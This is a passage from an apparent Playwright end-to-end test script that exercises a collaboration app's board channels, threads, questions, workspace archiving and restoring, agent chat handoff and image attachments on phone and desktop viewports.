        animations: "disabled",
      });
    }
    await mobile.route("https://example.org/releases", (route) =>
      route.fulfill({ body: "Release notes" })
    );
    const [external] = await Promise.all([
      phone.waitForEvent("popup"),
      phone.getByRole("link", { name: "Release notes" }).tap(),
    ]);
    await external.waitForURL("https://example.org/releases");
    await external.close();
    const phoneFile = await openBoardReport(phone, reportTitle);
    assert.equal(Math.round((await phoneFile.boundingBox()).width), 390);
    await phone.goBack();
    await phoneFile.waitFor({ state: "detached" });
    await phone.goForward();
    await phoneFile.getByRole("button", { name: "Open in workspace" }).click();
    await phone.waitForURL(
      (url) => url.pathname.endsWith("/w/" + subject.id) && url.searchParams.has("session")
    );
    await phoneFile.getByRole("heading", { name: reportTitle, exact: true }).waitFor();
    assert.equal(await phoneFile.getByRole("button", { name: "Open in workspace" }).count(), 0);
    await phone.goBack();
    await phoneFile.waitFor({ state: "detached" });
    assert.ok(new URL(phone.url()).pathname.endsWith("/w/" + subject.id));
    await phone.goto(base + "b/" + board.id + "?thread=1");
    await host.write("archiveWorkspace", { workspaceId: subject.id });
    await page.goto(base + "b/" + board.id + "?thread=1");
    for (const client of [page, phone]) {
      await openBoardReport(client, reportTitle, true);
      await client.getByRole("dialog").getByRole("button", { name: "Close", exact: true }).click();
    }
    await openBoardReport(phone, reportTitle, true);
    await rename(subject.workspace_path, subject.workspace_path + "-away");
    await writeFile(subject.workspace_path, "A regular file replaced the archived checkout.");
    await phoneFile.getByRole("button", { name: "Restore workspace" }).click();
    await phoneFile.getByText("Mobile verification's files are gone.").waitFor();
    assert.equal(await phoneFile.getByRole("button", { name: "Restore workspace" }).count(), 0);
    assert.equal((await host.read("workspace", { workspaceId: subject.id })).state, "archived");
    await phone.goBack();
    await phoneFile.waitFor({ state: "detached" });
    await rm(subject.workspace_path);
    await phone
      .getByRole("complementary", { name: "Thread" })
      .getByRole("button", { name: "report.md", exact: true })
      .click();
    await phoneFile.getByText("Mobile verification's files are gone.").waitFor();
    assert.equal(await phoneFile.getByRole("button", { name: "Restore workspace" }).count(), 0);
    await phone.goBack();
    await phoneFile.waitFor({ state: "detached" });
    await rename(subject.workspace_path + "-away", subject.workspace_path);
    await openBoardReport(page, reportTitle, true);
    await desktopFile.getByRole("button", { name: "Restore workspace" }).click();
    await desktopFile.getByRole("button", { name: "Open in workspace" }).waitFor();
    await desktopFile.getByRole("button", { name: "Close", exact: true }).click();
    assert.match(phone.url(), /\/s\/local\/b\/[^?]+\?thread=1/);
    await phone.getByRole("button", { name: "Back to channel" }).click();
    await phone.getByRole("button", { name: /2 replies.*Last reply/ }).waitFor();
    await phone.getByRole("button", { name: /2 replies/ }).click();
    // A reopened thread is a new pane. The one that is leaving may still be beside it.
    const panes = phone.getByRole("complementary", { name: "Thread", includeHidden: true });
    await panes.last().waitFor();
    await phone.goBack();
    // The channel is accessible while the outgoing thread still covers its header.
    await phone.getByRole("region", { name: "Channel messages" }).waitFor();
    await panes.first().waitFor({ state: "detached" });
    // A thread reopened just as it finished leaving is a new pane, and Back still removes it.
    await phone.getByRole("button", { name: /2 replies/ }).click();
    await panes.waitFor();
    await phone.evaluate(async () => {
      const press = (label) =>
        [...document.querySelectorAll("button")]
          .find((el) => label.test(el.ariaLabel ?? el.textContent))
          .click();
      press(/^Back to channel$/);
      await new Promise((drawn) => requestAnimationFrame(() => requestAnimationFrame(drawn)));
      // The exit's time passes with no frame drawn, as on a busy phone.
      for (const until = performance.now() + 300; performance.now() < until; );
      press(/2 replies/);
    });
    await panes.last().waitFor();
    await phone.goBack();
    await panes.first().waitFor({ state: "detached" });
    if (process.env.DEUS_BOARD_SCREENSHOTS) {
      await phone.screenshot({
        style: ".tsqd-parent-container{visibility:hidden!important}",
        path: path.join(process.env.DEUS_BOARD_SCREENSHOTS, "board-mobile-channel.png"),
        animations: "disabled",
      });
    }
    // On a phone the panel waits for its button, which takes 44px of touch, and slides over the channel.
    const phonePanel = phone.getByRole("complementary", { name: "Board panel" });
    assert.equal(await phonePanel.count(), 0);
    const phoneButton = phone.getByRole("button", { name: "Show panel" });
    assert.equal((await phoneButton.boundingBox()).height, 44);
    await phoneButton.tap();
    await phonePanel.getByRole("button", { name: /^Mobile verification.*1 question/ }).waitFor();
    await phonePanel.getByRole("button", { name: "Back to channel" }).tap();
    await phonePanel.waitFor({ state: "detached" });
    // A thread reached by Back puts the open panel away, so its own Back shows the channel.
    await phone.getByRole("button", { name: /2 replies/ }).click();
    await panes.waitFor();
    await phone.getByRole("button", { name: "Back to channel" }).click();
    await panes.waitFor({ state: "detached" });
    await phoneButton.tap();
    await phonePanel.waitFor();
    await phone.goBack();
    await panes.waitFor();
    await phonePanel.waitFor({ state: "detached" });
    await phone.getByRole("button", { name: "Back to channel" }).click();
    await panes.waitFor({ state: "detached" });
    await phone.getByRole("region", { name: "Channel messages" }).waitFor();
    assert.equal(await phonePanel.count(), 0);
    // This phone has never selected a workspace in the fixture's cloud organization.
    await phone.evaluate(async () => {
      const { queryClient } = await import("/src/shared/api/queryClient.ts");
      queryClient.setQueryData(["cloudOrganizations"], {
        available: true,
        accountId: "fixture",
        defaultOrganizationId: "release",
        items: [{ id: "release", name: "Release team", role: "owner", ready: true }],
      });
    });
    await phone.getByRole("button", { name: "Toggle Sidebar", exact: true }).click();
    await phone.getByRole("button", { name: /switch where workspaces run/ }).click();
    await phone.getByRole("menuitem", { name: /Release team/ }).click();
    await phone.waitForURL((url) => url.pathname.replace(/\/$/, "") === "/s/local");
    await phone.locator("[aria-label='Channel messages']").waitFor({ state: "detached" });

    await page.setViewportSize({ width: 1024, height: 900 });
    await page.getByRole("button", { name: "Back to channel" }).waitFor();
    assert.equal(await page.getByRole("region", { name: "Channel messages" }).count(), 0);
    assert.equal(await page.locator("[aria-label='Channel messages']").count(), 1);
    await page.setViewportSize({ width: 1440, height: 900 });
    await mobile.close();
    await page.getByRole("button", { name: "Close thread" }).click();
    await publish("Publish the checklist history");
    await feed.getByText(`Checklist item ${historySize}`, { exact: true }).waitFor();
    await idle();
    await page.reload();
    await feed.getByText(`Checklist item ${historySize}`, { exact: true }).waitFor();
    assert.equal(await feed.locator("article[data-seq]").count(), 40);
    // Both the thread and the questions in it have fallen off their latest pages.
    const questions = page.getByRole("button", { name: "2 questions", exact: true });
    await questions.click();
    await page.getByRole("menuitem", { name: /Which build/ }).click();
    const build = thread.locator("article[data-seq]").filter({ hasText: "Which build" });
    await build.getByRole("button", { name: "1 Desktop" }).waitFor();
    assert.ok(await build.evaluate((row) => row === document.activeElement));
    await reply.fill("Could I see the change first?");
    await reply.press("Enter");
    await thread.getByText("Could I see the change first?").waitFor();
    await questions.click();
    await page.getByRole("menuitem", { name: /Which build/ }).click();
    await build.getByRole("button", { name: "Other answer" }).click();
    const written = page.getByRole("textbox", { name: "Your answer…" });
    await written.fill("Both builds");
    await written.press("Enter");
    await build.getByText("Both builds").waitFor();
    await thread.getByRole("button", { name: "Back to latest" }).click();
    await thread
      .getByRole("button", { name: "Go to question, Which build should we review?" })
      .click();
    await thread.locator("article[data-seq]:focus").getByText("Both builds").waitFor();
    await page.getByRole("button", { name: "1 question", exact: true }).click();
    await thread
      .locator("article:focus")
      .getByRole("button", { name: "Write an answer" })
      .waitFor();
    await thread.getByRole("button", { name: "Close thread" }).click();
    await idle();
    await feed.getByRole("button", { name: "Load earlier" }).click();
    await feed.getByText("Checklist item 40", { exact: true }).waitFor();
    assert.deepEqual(
      await feed.evaluate(async (el) => {
        await new Promise((resolve) => requestAnimationFrame(() => requestAnimationFrame(resolve)));
        return [el.scrollHeight > el.clientHeight, el.scrollTop];
      }),
      [true, 0],
      "The reader stays at the start of a full page of earlier posts"
    );
    await feed.getByRole("button", { name: "Load earlier" }).click();
    await feed.getByText("Release checklist", { exact: true }).waitFor();
    await feed.getByRole("button", { name: "Back to latest" }).click();
    await feed.getByText(`Checklist item ${historySize}`, { exact: true }).waitFor();
    // Let the initial scroll settle before appending a taller root to an already full page.
    await feed.evaluate(async () => {
      for (let frame = 0; frame < 15; frame++) await new Promise(requestAnimationFrame);
    });
    await publish("Publish the latest update");
    await feed.getByText("Final checklist update", { exact: true }).waitFor();
    await until(
      () => feed.evaluate((el) => el.scrollHeight - el.clientHeight - el.scrollTop <= 1),
      5000,
      "follow the latest post after the forty-row page fills"
    );
    await boardRow.locator("[aria-label='Unread posts']").waitFor({ state: "detached" });

    await idle();
    const sendResults = feed.getByRole("button", { name: "1 The release desk" });
    await sendResults.waitFor();
    const latestSeq = (await host.read("boards"))[0].last_seq;
    await host.write("setBoardReaction", {
      boardId: board.id,
      seq: latestSeq,
      emoji: "✅",
      active: true,
    });
    await panel.getByRole("tab", { name: "Settings" }).click();
    await panel.getByRole("button", { name: "Archive board", exact: true }).click();
    await boardRow.waitFor({ state: "hidden" });
    await page.reload();
    await page.getByText("The coordinator workspace is archived.", { exact: true }).waitFor();
    // Its panel can still be read, by a screen reader too, and nothing in it changes.
    assert.ok(await panel.getByRole("button", { name: /^Coordinator/ }).isDisabled());
    await panel.getByRole("tab", { name: "Settings" }).click();
    for (const name of ["Name", "Instructions"])
      assert.ok(await panel.getByRole("textbox", { name }).isDisabled());
    assert.equal(await panel.getByRole("button", { name: "Archive board" }).count(), 0);
    await panel.getByRole("tab", { name: "Models" }).click();
    const savedModel = panel.getByRole("button", { name: "Coordinator model, Sonnet" });
    const savedWorkers = panel.getByRole("group", { name: "Workers" });
    await savedWorkers.getByText("Sonnet", { exact: true }).waitFor();
    assert.equal(await panel.locator("[inert]").count(), 0);
    for (const control of [savedModel, savedWorkers.getByRole("button", { name: "Add model" })]) {
      assert.ok(await control.isDisabled());
      const { x, y, width, height } = await control.boundingBox();
      await page.mouse.click(x + width / 2, y + height / 2);
      await page.mouse.click(x + 24, y + height / 2);
      assert.equal(await control.getAttribute("aria-expanded"), "false");
      assert.ok(await control.evaluate((el) => (el.focus(), el !== document.activeElement)));
    }
    assert.equal(await page.getByRole("dialog").count(), 0);
    if (process.env.DEUS_BOARD_SCREENSHOTS)
      await page.screenshot({
        style: ".tsqd-parent-container{visibility:hidden!important}",
        path: path.join(process.env.DEUS_BOARD_SCREENSHOTS, "panel-archived.png"),
        animations: "disabled",
      });
    await feed.getByText("Final checklist update", { exact: true }).waitFor();
    assert.equal(await page.getByRole("form", { name: "Channel message" }).count(), 0);
    assert.equal(await sendResults.count(), 0);
    assert.ok(
      await feed.getByRole("button", { name: "Check mark, 1 reaction · You" }).isDisabled()
    );
    assert.equal(await feed.getByRole("button", { name: "Add reaction" }).count(), 0);
    await host.write("updateWorkspace", { workspaceId: board.workspace_id, state: "ready" });
    await boardRow.waitFor();
    // The agent may archive a chat it started. Its board then delivers to the newest open chat.
    const handoffBoard = await createBoard("Release handoff");
    const handoffWorkspace = await host.read("workspace", {
      workspaceId: handoffBoard.workspace_id,
    });
    await publish("Start the handoff chat in " + handoffWorkspace.slug);
    let original;
    await until(
      async () => {
        const chats = await host.read("sessions", { workspaceId: handoffBoard.workspace_id });
        original = chats.find((chat) => chat.id !== handoffBoard.delivery_session_id)?.id;
        return original;
      },
      10000,
      "the handoff chat"
    );
    // Only a change of agent moves a board to a chat an agent started, and the fixture has one agent.
    const boardDb = new Database(database, { fileMustExist: true });
    boardDb
      .prepare("UPDATE boards SET delivery_session_id = ? WHERE id = ?")
      .run(original, handoffBoard.id);
    boardDb.close();
    await boards.getByRole("button", { name: /^release-handoff/ }).click();
    await host.write("sendMessage", {
      sessionId: subject.current_session_id,
      turnId: crypto.randomUUID(),
      content: "Check the release candidate",
      agentHarness: "claude-code",
      model: "sonnet",
      permissionMode: "bypass_permissions",
    });
    const waitingRow = boards.getByRole("button", { name: /^release-handoff/ });
    const count = waitingRow.getByLabel("1 question waiting");
    const decision = feed.locator("article[data-seq]").filter({ hasText: "Who should sign off" });
    const chip = decision.getByRole("link", { name: /Open workspace, Mobile verification/ });
    await count.waitFor();
    await chip.locator("canvas").waitFor();
    assert.match(await chip.getAttribute("title"), /working/i);
    assert.equal(await chip.innerText(), "Mobile verification");
    const pick = decision.getByRole("button", { name: /1 Ask the release captain/ });
    await pick.waitFor();
    assert.equal(await decision.locator("button a, button button").count(), 0);
    const nameBox = () => waitingRow.getByText("release-handoff", { exact: true }).boundingBox();
    await panel
      .getByRole("button", { name: /^Mobile verification.*1 question.*Working/ })
      .waitFor();
    await decision.hover();
    await decision.getByRole("button", { name: "Reply in thread" }).click();
    // Both actions stay accessible in the smallest resizable channel.
    await page.setViewportSize({ width: 1216, height: 900 });
    await divider.press("Home");
    await until(async () => (await channelWidth()) < 250, 4000, "narrow board channel");
    await page.getByRole("button", { name: "1 question", exact: true }).click();
    await thread.locator("article[data-seq='1']:focus").waitFor();
    // The Boards section re-expands after the coordinator's restore above; measure once it has settled.
    let beforeAnswer;
    await until(
      async () => {
        const box = await nameBox();
        const still = JSON.stringify(box) === JSON.stringify(beforeAnswer);
        beforeAnswer = box;
        return still;
      },
      5000,
      "the sidebar to settle"
    );
    await thread.getByRole("button", { name: /1 Ask the release captain/ }).click();
    await count.waitFor({ state: "detached" });
    await decision.getByRole("list").waitFor();
    assert.equal(await pick.count(), 0);
    await thread.getByRole("list").first().waitFor();
    await thread.getByRole("button", { name: "Close thread" }).click();
    await panel.getByRole("button", { name: /^Mobile verification Working$/ }).waitFor();
    assert.deepEqual(await nameBox(), beforeAnswer);
    await page.setViewportSize({ width: 1440, height: 900 });
    const decisionThread = await host.read("boardThread", { boardId: handoffBoard.id, thread: 1 });
    assert.deepEqual(
      decisionThread.replies.map((post) => post.body),
      [options[0]]
    );
    child.send("finish-review");
    await chip.locator("canvas").waitFor({ state: "detached" });
    // The person started it, so posts about it leave it in its project. A board's own are only under the board.
    await page.locator(`[data-workspace-id="${subject.id}"]`).waitFor();
    assert.equal(
      await boards.getByRole("button", { name: "Mobile verification", exact: true }).count(),
      0
    );
    assert.equal(
      await page.locator(`[data-workspace-id="${handoffBoard.workspace_id}"]`).count(),
      0
    );
    const state = (await chip.getAttribute("title")).toLowerCase().split(", ").at(-1);
    assert.match(state, /^(idle|unread activity)$/);
    assert.equal(
      await chip.getByTitle("unread activity").count(),
      state === "unread activity" ? 1 : 0
    );
    await until(
      async () => (await host.read("session", { sessionId: original })).status === "idle"
    );
    await idle();
    const replacement = await host.write("createSession", {
      workspaceId: handoffBoard.workspace_id,
    });
    await host.write("updateSessionTitle", {
      sessionId: replacement.id,
      title: "Release follow-up",
    });
    await publish(`Archive chat ${original}`);
    await until(
      async () => (await host.read("session", { sessionId: original })).is_hidden,
      10000,
      "the agent archiving its board's original chat"
    );
    const handoffChannel = page.getByRole("textbox", { name: "Message #release-handoff" });
    await handoffChannel.fill(handoff);
    await handoffChannel.press("Enter");
    const switched = feed.getByRole("link", { name: "Sent to Coordinator · Release follow-up" });
    await switched.waitFor();
    assert.ok((await switched.getAttribute("href")).includes(replacement.id));
    const switchedBoard = (await host.read("boards")).find((b) => b.id === handoffBoard.id);
    assert.equal(switchedBoard.delivery_session_id, replacement.id);
    await switched
      .locator("xpath=ancestor::article")
      .getByRole("button", { name: "1 reply" })
      .click();
    await thread.getByText("The handoff is ready.", { exact: true }).waitFor();

    // A mixed drop keeps the image, which survives closing its thread and sends without a caption.
    await reply.evaluate(
      (el, png) => {
        const data = new DataTransfer();
        data.items.add(new File(["notes"], "notes.txt", { type: "text/plain" }));
        data.items.add(
          new File([Uint8Array.from(atob(png), (c) => c.charCodeAt(0))], "handoff.png", {
            type: "image/png",
          })
        );
        el.dispatchEvent(
          new DragEvent("drop", { bubbles: true, cancelable: true, dataTransfer: data })
        );
      },
      await readFile(screenshotFile, "base64")
    );
    await page.getByText("Attach PNG, JPEG, GIF, or WebP images.", { exact: true }).waitFor();
    await thread.getByRole("button", { name: "Preview image handoff.png" }).waitFor();
    await thread.getByRole("button", { name: "Close thread" }).click();
    await thread.waitFor({ state: "detached" });
    await switched
      .locator("xpath=ancestor::article")
      .getByRole("button", { name: "1 reply" })
      .click();
    await thread.getByRole("button", { name: "Preview image handoff.png" }).waitFor();
    await reply.press("Enter");
    const imageOnly = thread
      .getByRole("img", { name: "handoff.png" })
      .locator("xpath=ancestor::article[@data-seq]");
    await imageOnly
      .getByRole("link", { name: "Sent to Coordinator · Release follow-up" })
      .waitFor();

    await checkDirectBoard(page, host, saves);
    passed = true;
    console.log("Board journey passed");
  } catch (error) {
    console.error("Board journey diagnostics:", dir);
    throw error;
  } finally {
    await browser?.close();
    await vite?.close();
    host?.close();
    if (child.exitCode === null && child.signalCode === null) {
      const stopped = once(child, "exit");
      child.kill("SIGTERM");
      const timer = setTimeout(() => child.kill("SIGKILL"), 5000);
      await stopped;
      clearTimeout(timer);
    }
    await log.close();
    if (passed && !process.env.DEUS_BOARD_LAB_ROOT) await rm(dir, { recursive: true, force: true });
  }
}

if (process.send) await backendProcess();
else await run();
